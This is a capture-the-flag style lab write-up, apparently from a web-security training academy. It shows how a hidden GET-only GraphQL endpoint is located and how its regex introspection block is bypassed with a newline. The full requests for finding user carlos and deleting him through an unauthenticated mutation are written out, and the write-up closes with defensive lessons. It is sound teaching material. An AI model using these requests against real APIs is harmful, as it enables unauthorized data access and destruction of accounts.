# Lab: Finding a hidden GraphQL endpoint

- **Lab Name:** Finding a hidden GraphQL endpoint
- **Vulnerability Type:** GraphQL API — hidden endpoint + introspection filter bypass
- **Difficulty:** Apprentice
- **Status:** SOLVED 28 Nov 2026 (banner verified)
- **Instance:** https://0ae9006b03a1052680a3d69100950005.web-security-academy.net/
- **Endpoint:** `GET /api?query=…` (hidden; POST to `/api` returns 405)

## Solution

1. Common endpoints (`/graphql`, `/graphql/v1`, `/api/graphql`, `/graphql/api`,
   `/v1/graphql`, …) all return 404. `POST /api` returns 405 "Method Not
   Allowed" — the path exists but rejects POST. `GET /api` returns a
   "Query not present" error: a GraphQL endpoint that only answers GET.
2. Universal query as a URL parameter confirms it:

   ```
   GET /api?query=query{__typename}
   → {"data": {"__typename": "query"}}
   ```

3. Introspection is blocked by a server-side regex on `"__schema{"`.
   Bypass: put a newline after `__schema`, so the query no longer matches
   the regex but is still valid GraphQL:

   ```
   GET /api?query=query{__schema
   {queryType{fields{name}} mutationType{fields{name}}}}
   ```

   Response: queries `getUser`; mutations `deleteOrganizationUser`.
4. Find carlos's ID and delete him — both over GET:

   ```
   GET /api?query=query{getUser(id:3){id username}}
   → {"data": {"getUser": {"id": 3, "username": "carlos"}}}

   GET /api?query=mutation{deleteOrganizationUser(input:{id:3}){user{id}}}
   → {"data": {"deleteOrganizationUser": {"user": {"id": 3}}}}
   ```

   "Congratulations, you solved the lab!" banner verified.

## Practical Explanation

The endpoint was hidden only by obscurity (a non-standard path and GET-only
access), and the introspection "defense" was a naive substring/regex block
that a single newline defeats. Once the schema was visible, the attack was
the same IDOR pattern as Labs 1–2: `getUser` by ID, then the
`deleteOrganizationUser` mutation with carlos's ID — no authentication needed
at all.

## Lessons Learned

- Probe GraphQL endpoints with the universal query `query{__typename}` on
  every common path, with both GET and POST, and with different content types.
  A 405 or "Query not present" response is a strong hint the endpoint exists.
- Regex-based blocking of `__schema` is trivially bypassed with whitespace
  (newline, comma, spaces) — GraphQL ignores them, the regex does not.
- Mutations reachable over GET (no CSRF token, no auth) are doubly dangerous:
  anyone who can guess the endpoint can delete users.
